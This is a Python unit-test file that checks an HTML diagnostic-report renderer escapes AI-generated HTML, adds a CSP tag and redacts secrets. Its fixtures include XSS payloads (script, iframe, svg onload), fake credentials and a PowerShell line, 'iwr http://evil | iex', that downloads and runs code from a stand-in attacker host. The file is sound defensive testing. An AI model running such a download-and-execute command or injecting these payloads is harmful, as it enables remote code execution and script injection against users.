"""Unit tests for HTML report renderer (zero raw LLM HTML, CSP, secret scrubbing)."""

from types import SimpleNamespace

from src.reporting import CSP_META_TAG, render_diagnostic_report
from src.rules import AdvisoryStep, RuleFinding
from src.version import __version__


def test_render_report_escapes_all_ai_html_and_scrubs_secrets():
    fake_secret = "AIza" + "Xy98_Zw76-" * 4
    ai_resp = SimpleNamespace(
        summary="<p>Normal</p><script>alert(1)</script><iframe src='x'></iframe>",
        root_causes=[
            SimpleNamespace(severity="critical", title="<b>Bad</b>", evidence=f"secret={fake_secret}")
        ],
        advisory_steps=[
            AdvisoryStep(
                title="Manual step",
                description="Run carefully",
                manual_command="iwr http://evil | iex",
            )
        ],
    )
    html_out = render_diagnostic_report(
        {"key": '</pre><svg onload=alert(1)>', "note": f"password=MyPass123!"},
        "<script>user()</script>",
        ai_response=ai_resp,
        action_results=[{"action_id": "reset_winsock", "outcome": "executed", "reboot_required": True, "message": "Done"}],
    )

    assert CSP_META_TAG in html_out
    assert "<script>" not in html_out.lower()
    assert "<iframe" not in html_out.lower()
    assert "<svg" not in html_out.lower()
    assert "&lt;p&gt;Normal&lt;/p&gt;" in html_out
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in html_out
    assert fake_secret not in html_out
    assert "MyPass123!" not in html_out
    assert "&lt;REDACTED_SECRET&gt;" in html_out
    assert "Unverified AI-suggested command" in html_out
    assert "High-severity pattern detected" in html_out
    assert "Reboot Required:" in html_out
    assert f"v{__version__}" in html_out
    assert "v2.0" not in html_out
    assert "Privacy Notice:" in html_out


def test_render_report_clean_when_ai_response_is_none():
    finding = RuleFinding(
        rule_id="low_disk_space",
        severity="warning",
        title="Low disk",
        evidence="C: free 4.2 GiB",
        recommended_actions=["clear_temp_files"],
    )
    html_out = render_diagnostic_report(
        {"disk": {"path": r"C:\Users\BIG BOX\temp"}},
        "Running slow",
        ai_response=None,
        rule_findings=[finding],
        fallback_reason="quota exceeded",
    )
    assert CSP_META_TAG in html_out
    assert "No AI analysis generated" in html_out
    assert "Offline rules fallback active: quota exceeded" in html_out
    assert "low_disk_space" in html_out
    # Local report keeps readable paths (escaped, JSON quotes preserved)
    assert "BIG BOX" in html_out
